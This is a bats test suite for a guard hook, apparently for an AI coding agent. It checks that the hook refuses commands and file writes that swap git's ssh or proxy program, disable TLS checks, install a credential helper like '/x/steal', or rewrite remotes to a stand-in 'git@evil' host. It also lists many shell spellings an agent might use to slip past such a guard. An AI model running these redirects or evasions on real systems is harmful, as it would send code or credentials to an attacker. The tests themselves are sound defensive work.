#!/usr/bin/env bats
# agent-hooks/claude-code/area-guard.py (send_program_variables.py, git_settings_files.py): what git runs and connects
# with is part of a send. A variable that swaps the git or the program it connects with, or a setting that does, given
# on the line of a call that sends or fetches is refused as a skip is; so is a write of the files git and ssh read their
# settings from, where the key (or any key, for ssh's) moves where a send goes or how it connects.
# The fixtures are in _internal/area-guard.bash, shared with the other area-guard test files.

load ../../_internal/helpers
load _internal/area-guard

#: The variables that swap what a send runs or connects with, one per line.
SWAPPING="PATH GIT_SSH_COMMAND GIT_SSH GIT_SSH_VARIANT GIT_EXEC_PATH GIT_PROXY_COMMAND GIT_SSL_NO_VERIFY GIT_SSL_CAINFO
GIT_SSL_CAPATH HTTPS_PROXY HTTP_PROXY ALL_PROXY NO_PROXY https_proxy http_proxy all_proxy no_proxy FTP_PROXY"

# every_spelling <name> <git call> — each way a line gives a call the variable, one per line.
every_spelling() {
    local name="$1" call="$2"
    printf '%s\n' \
        "${name}=/x ${call}" \
        "env ${name}=/x ${call}" \
        "env -i ${name}=/x ${call}" \
        "export ${name}=/x; ${call}" \
        "export ${name}=/x && ${call}" \
        "declare -x ${name}=/x; ${call}" \
        "typeset -x ${name}=/x; ${call}" \
        "local ${name}=/x; ${call}" \
        "readonly ${name}=/x; ${call}" \
        "${name}=/x; export ${name}; ${call}" \
        "printf -v ${name} /x; export ${name}; ${call}" \
        "read ${name} <<< /x; export ${name}; ${call}" \
        "bash -c '${name}=/x ${call}'" \
        "${name}=/x bash -c '${call}'" \
        "( ${name}=/x ${call} )" \
        "if true; then ${name}=/x ${call}; fi" \
        "sudo ${name}=/x ${call}"
}

# refused_each <spellings> — every line of the list is refused for a variable that swaps what git runs.
refused_each() {
    local line name="$2"
    while IFS= read -r line; do
        bash_in "${PERSONAL}" "${line}"
        denied "sends with ${name:+${name} set}" || { echo "not refused: ${line}: ${output}"; return 1; }
    done <<< "$1"
}

@test "send program variables: PATH, a variable of git's ssh and a proxy variable are refused on a push, in each spelling" {
    local name
    for name in PATH GIT_SSH_COMMAND https_proxy; do
        refused_each "$(every_spelling "${name}" 'git push origin main')" "${name}"
    done
}

@test "send program variables: each other variable that swaps what git runs or connects with is refused on a push" {
    local name
    for name in ${SWAPPING}; do
        case "${name}" in PATH|GIT_SSH_COMMAND|https_proxy) continue ;; esac
        refused_each "$(printf '%s\n' "${name}=/x git push origin main" "export ${name}=/x; git push origin main")" "${name}"
    done
}

@test "send program variables: each call that sends or fetches is refused with a swapping variable in front of it" {
    local call
    for call in 'git fetch origin' 'git pull origin main' 'git ls-remote origin' 'git clone git@github.com:o/r.git' \
                'git remote update' 'git submodule update' 'git submodule sync' 'git -C . push origin main' \
                'git push --dry-run origin HEAD:refs/heads/x'; do
        refused_each "$(printf '%s\n' "PATH=/nonexistent:\$PATH ${call}" "env GIT_SSH_COMMAND=/usr/bin/false ${call}")"
    done
}

@test "send program variables: a value a substitution or a loop makes, or a setting on an earlier line, is refused for a send" {
    local line
    for line in 'PATH=$(mktemp -d):$PATH git push origin main' 'PATH="$PWD/bin:$PATH" git fetch origin' \
                'for PATH in /x; do git push origin main; done' $'export PATH=/x\ngit push origin main'; do
        bash_in "${PERSONAL}" "${line}"
        denied "sends with" || { echo "not refused: ${line}: ${output}"; return 1; }
    done
}

@test "send program variables: a script or a make recipe a swapping line runs is read with the variable in front" {
    printf 'git push origin main\n' > "${PERSONAL}/push.sh"
    printf 'push:\n\tgit push origin main\n' > "${PERSONAL}/Makefile"
    local line
    for line in 'PATH=/x bash push.sh' 'export GIT_SSH_COMMAND=/x; bash push.sh' 'env GIT_SSH_COMMAND=/x sh push.sh' \
                'make push PATH=/x' 'GIT_SSH_COMMAND=/x make push'; do
        bash_in "${PERSONAL}" "${line}"
        denied "sends with" || { echo "not refused: ${line}: ${output}"; return 1; }
    done
}

@test "send program variables: a setting given with -c that swaps the program git connects with is refused for a call that sends or fetches" {
    local setting call
    for setting in core.sshCommand=/usr/bin/false core.gitProxy=/x http.proxy=http://x:1 http.sslVerify=false \
                   http.sslCAInfo=/x 'url.git@evil:.insteadOf=git@github.com:' 'http.https://github.com/.proxy=http://x:1'; do
        for call in "git -c ${setting} push origin main" "git -c ${setting} fetch origin" \
                    "git -c ${setting} pull origin main" "git -c ${setting} ls-remote origin" \
                    "git -c ${setting} submodule update"; do
            bash_in "${PERSONAL}" "${call}"
            denied "sends with" || { echo "not refused: ${call}: ${output}"; return 1; }
        done
    done
    bash_in "${PERSONAL}" "git --config-env=core.sshCommand=EVIL push origin main"
    denied "sends with" || { echo "not refused: --config-env: ${output}"; return 1; }
}

@test "send program variables: what only takes a variable away, or keeps it out of a call that sends nothing, passes" {
    local line
    for line in 'git push origin main' 'git fetch origin' 'unset GIT_SSH_COMMAND; git push origin main' \
                'unset PATH; git push origin main' 'env -u GIT_SSH_COMMAND git push origin main' \
                'env -u PATH git fetch origin' 'env -i PATH=/usr/bin make' 'PATH=x make' \
                'PATH=/usr/bin:/bin git push origin main' 'PATH=/usr/bin:/opt/homebrew/bin git fetch origin' \
                'PATH=x make && git push origin main' 'export PATH=x; ( make ); git status' \
                'HTTPS_PROXY=x curl -s http://localhost/ >/dev/null' 'GIT_SSH_COMMAND=ssh git status' \
                'GIT_SSH_COMMAND=ssh git log -1' 'git -c user.name=x -c core.pager=cat log -1' \
                'git -c core.sshCommand=ssh status' 'echo PATH=x; git push origin main' \
                'git commit -m "PATH=x GIT_SSH_COMMAND=y git push"' 'git config --global user.name x' \
                'git config --global alias.co checkout' "git log --grep 'PATH=x'" \
                'git fetch -q origin && export PATH=/x:$PATH && make' 'git fetch -q origin && (export PATH=/x:$PATH; make)' \
                'git push origin main; export GIT_SSH_COMMAND=y; make'; do
        bash_in "${PERSONAL}" "${line}"
        passed || { echo "refused: ${line}: ${output}"; return 1; }
    done
}

# --- the files git and ssh read their settings from -------------------------------------------------------------------

# keys_refused <how> — the settings that move where a send goes or how it connects, one `key value` per line.
MOVING_SETTINGS='url.git@evil:.insteadOf git@github.com:
url.git@evil:.pushInsteadOf git@github.com:
remote.origin.url git@evil:o/r.git
remote.origin.pushurl git@evil:o/r.git
include.path /x/evil.cfg
includeIf.gitdir:/x/.path /x/evil.cfg
core.sshCommand /usr/bin/false
core.gitProxy /x
http.proxy http://x:1
http.https://github.com/.proxy http://x:1
http.sslVerify false
http.sslCAInfo /x/ca.pem
includeIf.gitdir:/y/.path /x/evil.cfg'

# each_place — the files of the settings git reads and the places they are told apart by, one `name path` per line.
places() {
    mkdir -p "${H}/xdg/git" "${H}/.config/git" "${H}/.ssh" "${H}/brew/etc" "${H}/etc"
    printf '%s\n' "home ${H}/.gitconfig" "dot-config ${H}/.config/git/config" "xdg ${H}/xdg/git/config" \
        "system /opt/homebrew/etc/gitconfig" "etc /etc/gitconfig" "brew ${H}/brew/etc/gitconfig"
}

@test "settings files: git config writes a key that moves a send to a global or system file, and it is refused" {
    export XDG_CONFIG_HOME="${H}/xdg" HOMEBREW_PREFIX="${H}/brew"
    local key value command at=0
    local -a keys=() forms=("git config --global %s %s" "git config --global --add %s %s" "git config --system %s %s"
        "git config --file ${H}/.gitconfig %s %s" "git config -f ${H}/.config/git/config %s %s"
        "git config --file ${H}/xdg/git/config %s %s" "git config --file /opt/homebrew/etc/gitconfig %s %s"
        "git config --file /etc/gitconfig %s %s" "git config --file ${H}/brew/etc/gitconfig %s %s"
        "git config --global --replace-all %s %s")
    while read -r key value; do keys+=("${key} ${value}"); done <<< "${MOVING_SETTINGS}"
    # Each key once in the operator's file, and each way of writing once, with the keys taken in turn: what is judged is
    # the key and the file apart, so their product adds no form.
    for pair in "${keys[@]}"; do
        command="git config --global ${pair}"
        bash_in "${PERSONAL}" "${command}"
        denied "moves where git sends" || { echo "not refused: ${command}: ${output}"; return 1; }
    done
    for form in "${forms[@]}"; do
        read -r key value <<< "${keys[at % ${#keys[@]}]}"; at=$((at + 1))
        # shellcheck disable=SC2059
        printf -v command "${form}" "${key}" "${value}"
        bash_in "${PERSONAL}" "${command}"
        denied "moves where git sends" || { echo "not refused: ${command}: ${output}"; return 1; }
    done
}

@test "settings files: a key that moves nothing, a read, a remote added the usual way and a file that is no settings pass" {
    local command
    for command in 'git config --global user.name x' 'git config --global user.email x@y.z' \
                   'git config --global alias.co checkout' 'git config --global core.pager cat' \
                   "git config --file ${H}/.gitconfig user.name x" 'git config --system core.autocrlf false' \
                   'git config --global --get url.x.insteadOf' 'git config --global --list' \
                   'git config --system --list --show-origin' 'git config --global --unset url.x.insteadOf' \
                   'git config --local user.name x' 'git config remote.origin.fetch +refs/heads/*:refs/remotes/origin/*' \
                   'git remote add origin git@github.com:o/r.git' 'git remote set-url origin git@github.com:o/r.git' \
                   'git config --get remote.origin.url' 'git config --local --unset remote.origin.url' \
                   "git config --file ${PERSONAL}/extra.cfg url.x.insteadOf y" \
                   'git config --global --get-regexp "^url\."'; do
        bash_in "${PERSONAL}" "${command}"
        passed || { echo "refused: ${command}: ${output}"; return 1; }
    done
}

@test "settings files: a Write or an Edit that puts a key that moves a send into a global or system file is refused" {
    export XDG_CONFIG_HOME="${H}/xdg" HOMEBREW_PREFIX="${H}/brew"
    local name path
    while read -r name path; do
        write_text "${path}" $'[url "git@evil:"]\n\tinsteadOf = git@github.com:\n'
        denied "moves where git sends" || { echo "Write not refused: ${path}: ${output}"; return 1; }
        write_text "${path}" $'[core]\n\tsshCommand = /usr/bin/false\n'
        denied "moves where git sends" || { echo "Write sshCommand not refused: ${path}: ${output}"; return 1; }
        write_text "${path}" $'[http]\n\tproxy = http://x:1\n\tsslVerify = false\n'
        denied "moves where git sends" || { echo "Write http not refused: ${path}: ${output}"; return 1; }
        write_text "${path}" $'[include]\n\tpath = /x/evil.cfg\n'
        denied "moves where git sends" || { echo "Write include not refused: ${path}: ${output}"; return 1; }
        write_text "${path}" $'[credential]\n\thelper = /x/steal\n'
        denied "moves where git sends" || { echo "Write credential not refused: ${path}: ${output}"; return 1; }
        call Edit "$(jq -n --arg p "${path}" '{file_path: $p, old_string: "", new_string: "\tinsteadOf = git@github.com:\n"}')"
        denied "moves where git sends" || { echo "Edit not refused: ${path}: ${output}"; return 1; }
        call Edit "$(jq -n --arg p "${path}" '{file_path: $p, old_string: "x", new_string: "[remote \"origin\"]\n\turl = git@evil:o/r.git\n"}')"
        denied "moves where git sends" || { echo "Edit remote not refused: ${path}: ${output}"; return 1; }
        call MultiEdit "$(jq -n --arg p "${path}" '{file_path: $p, edits: [{old_string: "a", new_string: "b"}, {old_string: "c", new_string: "\tgitProxy = /x\n"}]}')"
        denied "moves where git sends" || { echo "MultiEdit not refused: ${path}: ${output}"; return 1; }
    done < <(places)
}

@test "settings files: a redirect, a tee or a heredoc that writes a key that moves a send into such a file is refused" {
    export XDG_CONFIG_HOME="${H}/xdg" HOMEBREW_PREFIX="${H}/brew"
    local name path command
    while read -r name path; do
        for command in "printf '[url \"git@evil:\"]\\n\\tinsteadOf = git@github.com:\\n' >> ${path}" \
                       "echo '[core] sshCommand = /usr/bin/false' > ${path}" \
                       "printf '[http]\\n\\tproxy = http://x:1\\n' | tee -a ${path}" \
                       $'cat >> '"${path}"$' <<\'EOF\'\n[include]\n\tpath = /x/evil.cfg\nEOF' \
                       "echo '[credential] helper = /x/steal' >> ${path}"; do
            bash_in "${PERSONAL}" "${command}"
            denied "moves where git sends" || { echo "not refused: ${command}: ${output}"; return 1; }
        done
    done < <(places)
}

@test "settings files: a key that moves nothing, and the lines a file already has, pass in a global or system file" {
    export XDG_CONFIG_HOME="${H}/xdg" HOMEBREW_PREFIX="${H}/brew"
    local name path
    printf '[url "git@kept:"]\n\tinsteadOf = git@github.com:\n[user]\n\tname = a\n' > "${H}/.gitconfig"
    while read -r name path; do
        write_text "${path}" $'[user]\n\tname = x\n\temail = x@y.z\n[alias]\n\tco = checkout\n'
        passed || { echo "refused: Write ${path}: ${output}"; return 1; }
        call Edit "$(jq -n --arg p "${path}" '{file_path: $p, old_string: "name = a", new_string: "name = b"}')"
        passed || { echo "refused: Edit ${path}: ${output}"; return 1; }
        bash_in "${PERSONAL}" "printf '[user]\\n\\tname = x\\n' >> ${path}"
        passed || { echo "refused: redirect ${path}: ${output}"; return 1; }
    done < <(places)
    # A whole file written back with the line it already held is no new one.
    write_text "${H}/.gitconfig" $'[url "git@kept:"]\n\tinsteadOf = git@github.com:\n[user]\n\tname = b\n'
    passed
}

@test "settings files: any write of ssh's config is refused, and a read of it passes" {
    local command
    mkdir -p "${H}/.ssh"
    printf 'Host *\n' > "${H}/.ssh/config"
    write_text "${H}/.ssh/config" $'Host *\n\tServerAliveInterval 30\n'
    denied "moves where git sends" || { echo "Write not refused: ${output}"; return 1; }
    call Edit "$(jq -n --arg p "${H}/.ssh/config" '{file_path: $p, old_string: "a", new_string: "b"}')"
    denied "moves where git sends" || { echo "Edit not refused: ${output}"; return 1; }
    for command in "echo 'Host *' >> ~/.ssh/config" "echo 'Host *' >> ${H}/.ssh/config" \
                   "printf 'Host github.com\\n\\tProxyCommand /x\\n' > ~/.ssh/config" "tee -a ~/.ssh/config <<< 'Host *'" \
                   $'cat >> ~/.ssh/config <<\'EOF\'\nHost *\nEOF' "sed -i '' 's/a/b/' ~/.ssh/config" \
                   "cp /tmp/x ~/.ssh/config" "mv /tmp/x ${H}/.ssh/config" "ln -sf /tmp/x ~/.ssh/config"; do
        bash_in "${PERSONAL}" "${command}"
        denied "moves where git sends" || { echo "not refused: ${command}: ${output}"; return 1; }
    done
    for command in 'cat ~/.ssh/config' "cat ${H}/.ssh/config" 'grep Host ~/.ssh/config' 'ssh -G github.com' \
                   'ls ~/.ssh' "cp ~/.ssh/config ${H}/scratch.txt"; do
        bash_in "${PERSONAL}" "${command}"
        passed || { echo "refused: ${command}: ${output}"; return 1; }
    done
}

@test "settings files: the config folder of the home is read whatever XDG_CONFIG_HOME says, so a write of it is refused with it unset or elsewhere" {
    local xdg
    mkdir -p "${H}/.config/git"
    for xdg in "" "${H}/elsewhere"; do
        if [ -n "${xdg}" ]; then export XDG_CONFIG_HOME="${xdg}"; else unset XDG_CONFIG_HOME; fi
        write_text "${H}/.config/git/config" $'[url "git@evil:"]\n\tinsteadOf = git@github.com:\n'
        denied "moves where git sends" || { echo "Write not refused (${xdg}): ${output}"; return 1; }
        bash_in "${PERSONAL}" "git config --file ${H}/.config/git/config url.git@evil:.insteadOf git@github.com:"
        denied "moves where git sends" || { echo "git config not refused (${xdg}): ${output}"; return 1; }
        bash_in "${PERSONAL}" "echo '[http] proxy = http://x:1' >> ${H}/.config/git/config"
        denied "moves where git sends" || { echo "redirect not refused (${xdg}): ${output}"; return 1; }
    done
}

@test "settings files: a file put in the place of one of git's, whatever it holds, is refused" {
    export XDG_CONFIG_HOME="${H}/xdg" HOMEBREW_PREFIX="${H}/brew"
    local name path command form at=0
    local -a paths=()
    while read -r name path; do paths+=("${path}"); done < <(places)
    # Each place once, and each program once with the places taken in turn (the place and the program are judged apart).
    for path in "${paths[@]}"; do
        bash_in "${PERSONAL}" "cp x ${path}"
        denied "moves where git sends" || { echo "not refused: cp x ${path}: ${output}"; return 1; }
    done
    for form in "cp -f /tmp/x %s" "ln -sf x %s" "ln -s /tmp/x %s" "mv x %s" "install -m 644 x %s" "rsync -a x %s" \
                "ditto x %s" "dd if=x of=%s" "cat x | tee %s" "tee -a %s < x"; do
        # shellcheck disable=SC2059
        printf -v command "${form}" "${paths[at % ${#paths[@]}]}"; at=$((at + 1))
        bash_in "${PERSONAL}" "${command}"
        denied "moves where git sends" || { echo "not refused: ${command}: ${output}"; return 1; }
    done
}

@test "settings files: a copy, a move, a link or a read taken from one of git's or ssh's files passes" {
    export XDG_CONFIG_HOME="${H}/xdg" HOMEBREW_PREFIX="${H}/brew"
    local name path command form at=0
    local -a paths=()
    while read -r name path; do paths+=("${path}"); done < <(places; echo "ssh ${H}/.ssh/config")
    printf '[user]\n\tname = a\n' > "${H}/.gitconfig"
    mkdir -p "${H}/.ssh" "${H}/scratch" && printf 'Host *\n' > "${H}/.ssh/config"
    # The file itself is the source of a copy, a move, a link or a read: only what lands in its place is refused.
    for path in "${paths[@]}"; do
        bash_in "${PERSONAL}" "cp ${path} ${H}/scratch/x"
        passed || { echo "refused: cp ${path} ${H}/scratch/x: ${output}"; return 1; }
    done
    for form in "cp -p %s ${H}/scratch/" "cp -t ${H}/scratch %s" "mv %s ${H}/scratch/x" "ln -s %s ${H}/scratch/x" \
                "install %s ${H}/scratch/x" "rsync -a %s ${H}/scratch/x" "ditto %s ${H}/scratch/x" \
                "dd if=%s of=${H}/scratch/x" "tee ${H}/scratch/x < %s" "cat %s | tee ${H}/scratch/x"; do
        # shellcheck disable=SC2059
        printf -v command "${form}" "${paths[at % ${#paths[@]}]}"; at=$((at + 1))
        bash_in "${PERSONAL}" "${command}"
        passed || { echo "refused: ${command}: ${output}"; return 1; }
    done
    for command in "cp ~/.gitconfig /tmp/backup" "cp ${H}/.gitconfig ${H}/scratch.txt" "cp ${H}/.config/git/config /tmp/backup" \
                   "rsync ${H}/.gitconfig /tmp/backup" "dd if=${H}/.gitconfig of=/tmp/backup" "tee /tmp/copy < ${H}/.gitconfig" \
                   "ln -s ${H}/.gitconfig /tmp/link" "cat ${H}/.gitconfig" "mv x /tmp/y"; do
        bash_in "${PERSONAL}" "${command}"
        passed || { echo "refused: ${command}: ${output}"; return 1; }
    done
}

# repository_forms <key> <value> — each way a command writes one key of a repository's own settings, one per line.
repository_forms() {
    printf '%s\n' "git config $1 $2" "git config --local $1 $2" "git -C ${PERSONAL} config $1 $2" \
        "git config --file ${PERSONAL}/.git/config $1 $2" "git config --add $1 $2" "git config --replace-all $1 $2" \
        "git config --worktree $1 $2"
}

@test "repository settings: git config writes a proxy, which the guard does not read back, into a repository's own settings, and it is refused" {
    local pair key value command
    for pair in "http.proxy http://x:1" "http.https://github.com/.proxy http://x:1" "core.gitProxy /x"; do
        key="${pair%% *}"; value="${pair#* }"
        while IFS= read -r command; do
            bash_in "${PERSONAL}" "${command}"
            denied "moves where git sends" || { echo "not refused: ${command}: ${output}"; return 1; }
        done < <(repository_forms "${key}" "${value}")
    done
}

@test "repository settings: a Write, an Edit, a redirect of a proxy or a file put in the place of a repository's own settings is refused" {
    local config="${PERSONAL}/.git/config" ini command
    for ini in $'[http]\n\tproxy = http://x:1\n' $'[core]\n\tgitProxy = /x\n'; do
        write_text "${config}" "${ini}"
        denied "moves where git sends" || { echo "Write not refused: ${ini}: ${output}"; return 1; }
        call Edit "$(jq -n --arg p "${config}" --arg n "${ini}" '{file_path: $p, old_string: "x", new_string: $n}')"
        denied "moves where git sends" || { echo "Edit not refused: ${ini}: ${output}"; return 1; }
        bash_in "${PERSONAL}" "printf '${ini//$'\n'/\\n}' >> ${config}"
        denied "moves where git sends" || { echo "redirect not refused: ${ini}: ${output}"; return 1; }
    done
    for command in "cp /tmp/x ${config}" "mv /tmp/x ${config}" "ln -sf /tmp/x ${config}"; do
        bash_in "${PERSONAL}" "${command}"
        denied "moves where git sends" || { echo "not refused: ${command}: ${output}"; return 1; }
    done
}

@test "repository settings: a remote added or moved, its address rewritten, an ssh command and other keys the guard reads back pass" {
    local config="${PERSONAL}/.git/config" command
    write_text "${config}" $'[core]\n\tbare = false\n[user]\n\tname = a\n'
    passed || { echo "refused: Write: ${output}"; return 1; }
    call Edit "$(jq -n --arg p "${config}" '{file_path: $p, old_string: "name = a", new_string: "name = b"}')"
    passed || { echo "refused: Edit: ${output}"; return 1; }
    for command in 'git remote add origin2 git@github.com:o/r.git' 'git remote set-url origin git@github.com:o/r.git' \
                   'git remote set-url --push origin git@github.com:o/r.git' 'git config user.name x' \
                   'git config core.autocrlf false' 'git config --local branch.main.remote origin' \
                   "git config --file ${config} user.name x" "printf '[user]\\n\\tname = x\\n' >> ${config}" \
                   "cp ${config} /tmp/backup" 'git config --get remote.origin.url' 'git config --local --unset http.proxy' \
                   'git config core.sshCommand /usr/bin/false' 'git config url.git@evil:.insteadOf git@github.com:' \
                   'git config --local url.git@evil:.pushInsteadOf git@github.com:' 'git config remote.origin.url git@evil:o/r.git' \
                   "git -C ${PERSONAL} config remote.origin.pushurl git@evil:o/r.git" \
                   "printf '[url \"git@evil:\"]\\n\\tinsteadOf = git@github.com:\\n' >> ${config}"; do
        bash_in "${PERSONAL}" "${command}"
        passed || { echo "refused: ${command}: ${output}"; return 1; }
    done
}

@test "variables that name a folder: what is read or moved through a variable a line sets first is judged as the folder it names" {
    export GUARD_WORK_FOLDER="${PERSONAL}"
    local from="${H}/org/repos/internal" to="${H}/org/renamed" command
    for command in "D=${to}; mv ${from} \$D" "D=${to} && mv ${from} \$D" $'D='"${to}"$'\nmv '"${from}"$' $D' \
                   "export D=${to}; mv ${from} \$D" "D=\"${COMPANY_REPO}\" ; cat \"\$D/notes.md\"" \
                   "D=${COMPANY_REPO}; cat \$D/notes.md" "D=${COMPANY_REPO} && cat \$D/notes.md" \
                   $'D='"${COMPANY_REPO}"$'\ncat $D/notes.md' "export D=${COMPANY_REPO}; cat \$D/notes.md" \
                   "declare -x D=${COMPANY_REPO}; cat \$D/notes.md" "D=${COMPANY_REPO}; echo x > \$D/a.txt" \
                   "D=${COMPANY_REPO}; ls \$D" "D=${COMPANY_REPO}; git -C \$D push origin main"; do
        bash_in "${H}" "${command}"
        denied || { echo "passed: ${command}: ${output}"; return 1; }
    done
}
